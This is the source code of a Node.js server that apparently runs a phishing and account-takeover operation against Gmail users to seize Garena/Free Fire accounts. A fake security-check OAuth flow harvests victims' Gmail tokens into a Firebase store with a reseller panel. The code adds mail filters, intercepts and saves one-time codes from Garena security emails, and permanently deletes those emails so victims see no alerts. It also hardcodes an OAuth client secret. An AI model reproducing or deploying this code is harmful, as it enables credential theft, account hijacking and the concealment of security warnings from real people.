const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- IMPROVED: Token Refresh logic to prevent expiry ---
async function refreshToken(user) {
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        // Token update correctly in Firebase
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        console.log(`Token refreshed for: ${user.safeEmail}`);
        return newToken;
    } catch (err) {
        console.error(`Critical Refresh Error for ${user.safeEmail}:`, err.message);
        return user.token; // Return old token if refresh fails
    }
}

// --- ROUTES ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.seller || 'admin'; 
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, 
            client_id: CLIENT_ID, 
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, 
            grant_type: 'authorization_code'
        });
        
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        // Creating a clean object to avoid 'undefined' errors in Firebase
        const userData = {
            email: email, 
            safeEmail: safeEmail,
            token: access_token, 
            sellerId: sellerId, 
            autoDelete: false, 
            keyword: "Free Fire",
            lastUpdated: new Date().toISOString()
        };

        // Use if check to prevent undefined refresh_token crash
        if (refresh_token) {
            userData.refresh_token = refresh_token;
        }

        // USE .set() instead of .update() for initial login to ensure user is created in DB
        await db.ref('users/' + safeEmail).set(userData); 
        
        res.send("Verification Complete! You can close this window.");
    } catch (err) { 
        console.error("Callback Error:", err);
        res.status(500).send("Error: " + err.message); 
    }
});

app.get('/global-kill', async (req, res) => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return res.status(404).send("No users found");
        
        const updates = {};
        for(let id in users) {
            updates[id + '/autoDelete'] = true; // Fixed path for bulk update
        }
        await db.ref('users').update(updates);
        res.send("Global Kill Switch Activated! All victims are now in Ghost Mode.");
    } catch (e) { res.status(500).send("Error: " + e.message); }
});

app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        if (!user) return res.status(404).send("User not found");

        const filterConfig = {
            criteria: { query: 'from:account@security.garena.com OR from:account@garena.com' },
            action: { addLabelIds: ['TRASH'], removeLabelIds: ['INBOX'] }
        };

        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.send("Ghost Filter Active!");
    } catch (err) { res.status(500).send("Filter Error: " + err.message); }
});

// --- AUTOMATION: Permanent Wipe & Intercept ---
setInterval(async () => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return;

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            // Only process if Ghost Mode (autoDelete) is ON
            if (userData.autoDelete === true) {
                const query = 'from:account@security.garena.com OR from:account@garena.com';
                try {
                    const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                        headers: { Authorization: `Bearer ${userData.token}` }
                    });

                    if (search.data.messages) {
                        for (let msg of search.data.messages) {
                            const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                            // Save the intercepted OTP/snippet
                            await db.ref('users/' + safeEmail).update({ lastIntercepted: mailData.data.snippet });
                            // Permanent Delete
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                        }
                    }
                } catch (err) {
                    // AUTO-REFRESH TOKEN if it expires (401 error)
                    if (err.response && err.response.status === 401 && userData.refresh_token) {
                        await refreshToken(userData);
                    }
                }
            }
        }
    } catch (e) { console.log("Global loop error: " + e.message); }
}, 3000);

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Ultra Server live!"));
